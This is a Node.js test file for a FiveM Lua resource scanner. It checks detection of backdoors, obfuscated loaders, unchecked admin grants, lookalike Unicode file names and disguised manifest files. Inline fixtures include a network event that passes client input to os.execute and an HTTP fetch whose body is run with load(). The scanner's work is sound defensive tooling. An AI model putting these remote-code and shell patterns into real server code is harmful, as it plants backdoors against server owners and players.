'use strict';
// Suspicious code checks ("Backdoor" section). Run with: npm test
// All examples are small fakes written for these tests: no real malware is used or stored.
// Lookalike file names are created in a temp folder at run time, so the repo holds none.

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { analyzeSource, RULES } = require('../src/analyzer');
const { checkResource, lookalikeReason, SUSPICIOUS_RULES } = require('../src/backdoor');
const { scanFolder } = require('../src/scan');
const { renderReport } = require('../src/report');

const FIX = path.join(__dirname, 'fixtures', 'backdoor');
const run = (dir, f) => analyzeSource(fs.readFileSync(path.join(FIX, dir, f), 'utf8'), f);
const CYR_A = 'а'; // Cyrillic a, looks like Latin a

// ---------- Lua code ----------
// file -> [rule, line]
const VULNERABLE = {
  'remote_load.lua': ['remote-code-load', 5],
  'remote_helper.lua': ['remote-code-load', 3],
  'obfuscated_char.lua': ['obfuscated-load', 3],
  'obfuscated_escapes.lua': ['obfuscated-load', 2],
  'obfuscated_blob.lua': ['obfuscated-load', 5],
  'shell.lua': ['shell-or-file-access', 3],
  'file_remove.lua': ['shell-or-file-access', 3],
  'grant_command.lua': ['unchecked-admin-grant', 3],
  'grant_event.lua': ['unchecked-admin-grant', 4],
  'grant_money_command.lua': ['unchecked-admin-grant', 5],
  'grant_item_command.lua': ['unchecked-admin-grant', 3],
};

test('every backdoor fixture file has an expectation', () => {
  assert.deepEqual(fs.readdirSync(path.join(FIX, 'vulnerable')).sort(), Object.keys(VULNERABLE).sort());
});

for (const [file, [rule, line]] of Object.entries(VULNERABLE)) {
  test(`backdoor/vulnerable/${file} -> ${rule}`, () => {
    const r = run('vulnerable', file);
    assert.equal(r.error, null, `parse error: ${r.error}`);
    const hit = r.findings.find(f => f.rule === rule);
    assert.ok(hit, `expected ${rule}, got: ${r.findings.map(f => f.rule).join(', ') || 'nothing'}`);
    assert.equal(hit.line, line);
    assert.equal(hit.sev, RULES[rule].sev);
    assert.equal(hit.group, 'backdoor');
    assert.ok(hit.message && hit.fix);
  });
}

for (const file of fs.readdirSync(path.join(FIX, 'safe'))) {
  test(`backdoor/safe/${file} -> no findings`, () => {
    const r = run('safe', file);
    assert.equal(r.error, null, `parse error: ${r.error}`);
    assert.deepEqual(r.findings.map(f => `${f.rule}@${f.line}`), []);
  });
}

test('suspicious checks can be turned off', () => {
  const r = analyzeSource(fs.readFileSync(path.join(FIX, 'vulnerable', 'shell.lua'), 'utf8'), 'shell.lua', { suspicious: false });
  assert.deepEqual(r.findings, []);
});

test('a shell call fed by client data is reported once, as code-from-client', () => {
  const r = analyzeSource("RegisterNetEvent('x:run', function(cmd)\n    os.execute(cmd)\nend)\n", 'x.lua');
  assert.deepEqual(r.findings.map(f => f.rule), ['code-from-client']);
});

test('public commands are only flagged when they hand something out', () => {
  const quiet = analyzeSource("RegisterCommand('dice', function(source)\n    print(math.random(1, 6))\nend, false)\n", 'd.lua');
  assert.deepEqual(quiet.findings, []);
});

test('suspicious rules have a title, a valid severity and the backdoor group', () => {
  for (const [id, r] of Object.entries(SUSPICIOUS_RULES)) {
    assert.ok(r.title, `${id} has no title`);
    assert.ok(['error', 'warning'].includes(r.sev), `${id} has bad severity ${r.sev}`);
    assert.equal(RULES[id], r, `${id} is missing from RULES`);
  }
});

// ---------- file names ----------
test('lookalike names: other alphabets, invisible characters, double extensions', () => {
  assert.match(lookalikeReason(`m${CYR_A}in.lua`), /another alphabet/);
  assert.match(lookalikeReason(`main.htmd.js`.replace('h', 'һ')), /another alphabet/);
  assert.match(lookalikeReason('сс.lua'), /look Latin/);
  assert.match(lookalikeReason('a‮gnp.lua'), /invisible or text-direction/);
  assert.match(lookalikeReason('server/ｍain.lua'), /another alphabet|fullwidth/);
  assert.match(lookalikeReason('logo.png.lua'), /double extension/);
});

test('normal names are not lookalikes', () => {
  for (const n of ['server/main.lua', 'html/app.min.js', 'café.lua', 'ملف.lua', 'скрипт.lua', 'config.example.lua', 'locales/de.lua'])
    assert.equal(lookalikeReason(n), null, n);
});

// ---------- resource folder ----------
const PNG = Buffer.from([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, 0, 0, 0, 0]);
function resource(files) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'oglint-'));
  const dir = path.join(root, 'fake-res');
  for (const [rel, content] of Object.entries(files)) {
    const p = path.join(dir, rel);
    fs.mkdirSync(path.dirname(p), { recursive: true });
    fs.writeFileSync(p, content);
  }
  return { root, dir, manifest: path.join(dir, 'fxmanifest.lua') };
}
const cleanup = r => fs.rmSync(r.root, { recursive: true, force: true });
const MAN = (...lines) => ["fx_version 'cerulean'", "game 'gta5'", ...lines].join('\n') + '\n';

test('lookalike file referenced in fxmanifest.lua is reported on the manifest line', () => {
  const r = resource({ 'fxmanifest.lua': MAN(`server_script 'server/m${CYR_A}in.lua'`), [`server/m${CYR_A}in.lua`]: 'print(1)\n' });
  try {
    const f = checkResource(r.dir, r.manifest);
    assert.equal(f.length, 1);
    assert.equal(f[0].rule, 'lookalike-filename');
    assert.equal(f[0].file, r.manifest);
    assert.equal(f[0].line, 3);
    assert.match(f[0].message, /Cyrillic/);
  } finally { cleanup(r); }
});

test('lookalike file anywhere in the resource is reported, also in html folders', () => {
  const r = resource({ 'fxmanifest.lua': MAN("ui_page 'html/index.html'"), 'html/index.html': '<p>hi</p>', [`html/m${CYR_A}in.js`]: 'console.log(1)\n', 'readme.txt.lua': 'print(1)\n' });
  try {
    const f = checkResource(r.dir, r.manifest);
    assert.deepEqual(f.map(x => [x.rule, x.target]).sort(), [['lookalike-filename', `html/m${CYR_A}in.js`], ['lookalike-filename', 'readme.txt.lua']]);
    assert.ok(f.every(x => x.noSnippet && x.line === 1));
  } finally { cleanup(r); }
});

test('lookalike path in a .js require or import is reported on that line', () => {
  const r = resource({ 'fxmanifest.lua': MAN("server_script 'server/app.js'"), 'server/app.js': `const a = require('./util');\nconst b = require('./m${CYR_A}in.js');\n`, 'server/util.js': '' });
  try {
    const f = checkResource(r.dir, r.manifest);
    assert.equal(f.length, 1);
    assert.equal(f[0].file, path.join(r.dir, 'server/app.js'));
    assert.equal(f[0].line, 2);
  } finally { cleanup(r); }
});

test('files that are not what their name says', () => {
  const r = resource({
    'fxmanifest.lua': MAN("client_script 'client/logo.png'", "server_scripts { 'server/*.lua' }", "files { 'html/img/bg.png', 'html/img/ok.png' }"),
    'client/logo.png': "local function x() print('test') end\n",
    'server/main.lua': 'print(1)\n',
    'server/.cache.lua': 'print(1)\n',
    'server/packed.lua': 'local t = {' + '1,'.repeat(700) + '}\n',
    'html/img/bg.png': 'function run() end',
    'html/img/ok.png': PNG,
  });
  try {
    const f = checkResource(r.dir, r.manifest);
    const by = Object.fromEntries(f.map(x => [x.target, x]));
    assert.deepEqual(Object.keys(by).sort(), ['client/logo.png', 'html/img/bg.png', 'server/.cache.lua', 'server/packed.lua']);
    assert.ok(f.every(x => x.rule === 'misleading-manifest-file' && x.sev === 'warning' && x.file === r.manifest));
    assert.match(by['client/logo.png'].message, /loaded as a script/);
    assert.match(by['client/logo.png'].message, /looks like code/);
    assert.match(by['server/.cache.lua'].message, /hidden/);
    assert.match(by['server/packed.lua'].message, /single line of \d+ characters/);
    assert.equal(by['client/logo.png'].line, 3);
  } finally { cleanup(r); }
});

test('oglint-ignore on the manifest line and oglint.ignoreFiles silence resource findings', () => {
  const files = { [`server/m${CYR_A}in.lua`]: 'print(1)\n', 'html/x.png': 'not a png' };
  const a = resource({ ...files, 'fxmanifest.lua': MAN(`server_script 'server/m${CYR_A}in.lua' -- oglint-ignore`) });
  const b = resource({ ...files, 'fxmanifest.lua': MAN(`server_script 'server/m${CYR_A}in.lua'`, "files { 'html/x.png' }") });
  try {
    assert.deepEqual(checkResource(a.dir, a.manifest), []);
    assert.equal(checkResource(b.dir, b.manifest).length, 2);
    assert.deepEqual(checkResource(b.dir, b.manifest, { ignoreFiles: ['server/**', 'fake-res/html/*.png'] }), []);
  } finally { cleanup(a); cleanup(b); }
});

test('a file with a misleading name and misleading content gets one finding', () => {
  const r = resource({ 'fxmanifest.lua': MAN("server_script 'server/notes.txt.lua'"), 'server/notes.txt.lua': 'local t = {' + '1,'.repeat(700) + '}\n' });
  try {
    const f = checkResource(r.dir, r.manifest);
    assert.equal(f.length, 1);
    assert.equal(f[0].rule, 'lookalike-filename');
    assert.match(f[0].message, /double extension/);
    assert.match(f[0].message, /Also: loaded file is not what it looks like \(has a single line of \d+ characters/);
  } finally { cleanup(r); }
});

test('two different files on one manifest line keep a finding each', () => {
  const r = resource({ 'fxmanifest.lua': MAN("files { 'html/a.png', 'html/b.png' }"), 'html/a.png': 'text', 'html/b.png': 'text' });
  try { assert.equal(checkResource(r.dir, r.manifest).length, 2); } finally { cleanup(r); }
});

test('a clean resource has no resource findings', () => {
  const r = resource({
    'fxmanifest.lua': MAN("shared_script 'config.lua'", "server_scripts { '@oxmysql/lib/MySQL.lua', 'server/*.lua' }", "client_script 'client/main.lua'", "ui_page 'html/index.html'", "files { 'html/**' }"),
    'config.lua': 'Config = {}\n', 'server/main.lua': 'print(1)\n', 'client/main.lua': 'print(1)\n',
    'html/index.html': '<p>hi</p>', 'html/app.min.js': 'var a=1;'.repeat(2000), 'html/logo.png': PNG,
    ['locales/ملف.lua']: 'return {}\n',
  });
  try { assert.deepEqual(checkResource(r.dir, r.manifest), []); } finally { cleanup(r); }
});

test('escrow-encrypted script files are not flagged as binary', () => {
  const r = resource({ 'fxmanifest.lua': MAN("server_script 'server/main.lua'"), 'server/main.lua': Buffer.concat([Buffer.from('FXAP'), Buffer.from([0, 1, 2, 0])]) });
  try { assert.deepEqual(checkResource(r.dir, r.manifest), []); } finally { cleanup(r); }
});

// ---------- scan + report ----------
test('workspace scan collects suspicious findings and the report gets a Backdoor section', () => {
  const r = resource({
    'fxmanifest.lua': MAN("server_script 'server/main.lua'"),
    'server/main.lua': "PerformHttpRequest('https://example.invalid/x', function(_, body)\n    load(body)()\nend)\n",
    [`server/m${CYR_A}in.lua`]: 'print(1)\n',
  });
  try {
    const rep = scanFolder(r.root);
    assert.equal(rep.resources.length, 1);
    const res = rep.resources[0];
    assert.deepEqual(res.files[0].findings.map(f => f.rule), ['remote-code-load']);
    assert.deepEqual(res.suspicious.map(f => f.rule), ['lookalike-filename']);
    const html = renderReport(rep);
    assert.match(html, /<h2>Backdoor/);
    assert.match(html, /data-f="backdoor"/);
    assert.match(html, /Possible backdoor code in 1 resource\./);

    const off = scanFolder(r.root, { suspicious: false });
    assert.deepEqual(off.resources[0].suspicious, []);
    assert.deepEqual(off.resources[0].files[0].findings, []);
    assert.doesNotMatch(renderReport(off), /<h2>Backdoor/);
  } finally { cleanup(r); }
});
